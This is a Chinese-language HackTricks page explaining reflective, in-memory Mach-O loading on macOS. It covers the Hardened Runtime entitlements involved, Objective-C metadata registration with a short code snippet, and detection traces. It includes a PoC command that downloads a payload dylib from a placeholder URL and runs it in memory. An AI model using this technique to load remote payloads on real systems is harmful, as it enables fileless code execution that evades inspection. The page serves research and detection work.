# <span class="translation-source-anchor" id="reflective-mach-o-loading-on-macos"></span>macOS 上的反射式 Mach-O 加载

{{#include ../../../banners/hacktricks-training.md}}

反射式加载器会从进程自身已有的字节映射 Mach-O 映像，然后对其进行链接并运行其初始化函数，而不需要系统加载器打开载荷文件。这属于**进程内代码执行**，不是权限提升或远程进程注入原语。<sup>[[2]](#references)</sup>

在近期版本的 macOS 上，旧的 `NSCreateObjectFileImageFromMemory`/`NSLinkModule` 路径会将映像写入磁盘。ReflectiveLoader 则嵌入了较旧的 Apple dyld 加载代码；Wardle 已在 macOS 15 和 26 上演示了这种做法。<sup>[[2]](#references)[[3]](#references)</sup>

如果加载器使用 Hardened Runtime，其未签名的内存中代码需要可执行内存例外，例如 `com.apple.security.cs.allow-unsigned-executable-memory` 或 `com.apple.security.cs.disable-executable-page-protection`；否则，代码签名强制机制会阻止代码执行。这是加载器的签名限制，而不是权限提升原语。参阅 [macOS 权利配置参考](../macos-security-protections/macos-dangerous-entitlements.md#comapplesecuritycsallow-unsigned-executable-memory)。<sup>[[2]](#references)</sup>

对于 PoC，请提供一个 URL，用于提供原始 Mach-O **bundle、framework 或 dylib**。其 `main.mm` 会拒绝空下载内容，并说明不支持使用 `LC_DYLD_CHAINED_FIXUPS` 的载荷。也接受本地路径名，但这种输入方式并非无文件工作流。URL 形式会将字节读入 `NSData`，并将其缓冲区和长度传递给 `custom_dlopen_from_memory`。<sup>[[4]](#references)</sup>

```bash
./PoC 'https://example.invalid/payload.dylib'
```

嵌入的加载器会调用 `ImageLoaderMachO::instantiateFromMemory`，随后调用 `image->link`。它会在链接完成后、**执行 `image->runInitializers` 之前**注册 Objective-C 元数据；<sup>[[5]](#references)</sup>如果未注册， 发送 Objective-C 消息的构造函数可能会因 `unrecognized selector sent to instance` 而失败。<sup>[[3]](#references)</sup>参阅 [dyld 的常规映像加载流程](macos-library-injection/macos-dyld-process.md#flow) 以及 [Mach-O 节参考](../macos-files-folders-and-binaries/universal-binaries-and-mach-o-format.md#objective-c-common-sections)。

## <span class="translation-source-anchor" id="activating-objective-c-metadata"></span>激活 Objective-C 元数据

与 dyld 的常规加载不同，嵌入较旧的映像加载器并不会自动让载荷的 Objective-C 元数据可供 `libobjc` 使用。<sup>[[3]](#references)</sup>经过改造的 LLVM JIT 方法会扫描已映射的 `__DATA` 和 `__DATA_CONST` Objective-C 节， 然后在运行构造函数之前执行以下步骤：<sup>[[1]](#references)[[5]](#references)[[6]](#references)</sup>

1. 按 `sizeof(SEL)` 的步长遍历 `__objc_selrefs`。使用 `sel_getName` 获取每个非空选择子的名称，将其传递给 `sel_registerName`，并将该节中的指针替换为规范的 `SEL`。
2. 从 `__objc_classlist` 收集类，并使用 `objc_readClassPair` 注册这些类，同时先解析超类依赖关系。
3. 将 `__objc_classrefs` 和 `__objc_superrefs` 中的引用改写为已注册的类或元类，并从 `__objc_catlist` 附加类别方法。

例如，`ObjCRuntime.cpp` 中的选择子修复等效于：<sup>[[6]](#references)</sup>

```objectivec
for (uint8_t *cursor = sectionStart;
     cursor < sectionStart + selRefsSectionSize;
     cursor += sizeof(SEL)) {
    SEL *selector = (SEL *)cursor;
    if (*selector == NULL) continue;
    *selector = sel_registerName(sel_getName(*selector));
}
```

该 PoC 依赖 Objective-C 运行时的内部行为，并不支持 Mach-O 格式的所有特性， 因此，其注册代码只是实现参考，并非通用的即插即用加载器。<sup>[[1]](#references)[[4]](#references)[[6]](#references)</sup>除了载荷定义的类，还需要注册所引用的 Apple 类和方法 以及载荷定义的类。<sup>[[3]](#references)</sup>

在作者的测试中，反射加载的映像不会出现在 `dyld_all_image_infos` 中。其匿名可执行映射可能会在 `vmmap` 中显示为未命名的 `dylib` 区域；采样到的帧可能显示为 `<unknown binary>`。这些只是检查线索，并不能可靠地将其归因于这个加载器；而且访问其他进程的任务信息受到 entitlement 限制。有关进程访问限制，请参阅 [macOS 内存转储](../macos-files-folders-and-binaries/macos-memory-dumping.md)。<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [macOS 上的 LLVM JIT、Objective-C 和 Swift：知识汇总](https://stanislaw.github.io/2018-09-03-llvm-jit-objc-and-swift-knowledge-dump.html)
- [2] [在 macOS 上恢复反射式代码加载（第一部分）](https://objective-see.org/blog/blog_0x7C.html)
- [3] [在 macOS 上恢复反射式代码加载（第二部分）](https://objective-see.org/blog/blog_0x82.html)
- [4] [ReflectiveLoader PoC main.mm](https://github.com/pwardle/ReflectiveLoader/blob/main/PoC/PoC/main.mm)
- [5] [ReflectiveLoader custom_dlfcn.cpp](https://github.com/pwardle/ReflectiveLoader/blob/main/loader/src/custom_dlfcn.cpp)
- [6] [ReflectiveLoader ObjCRuntime.cpp](https://github.com/pwardle/ReflectiveLoader/blob/main/loader/src/ObjCRuntime.cpp)
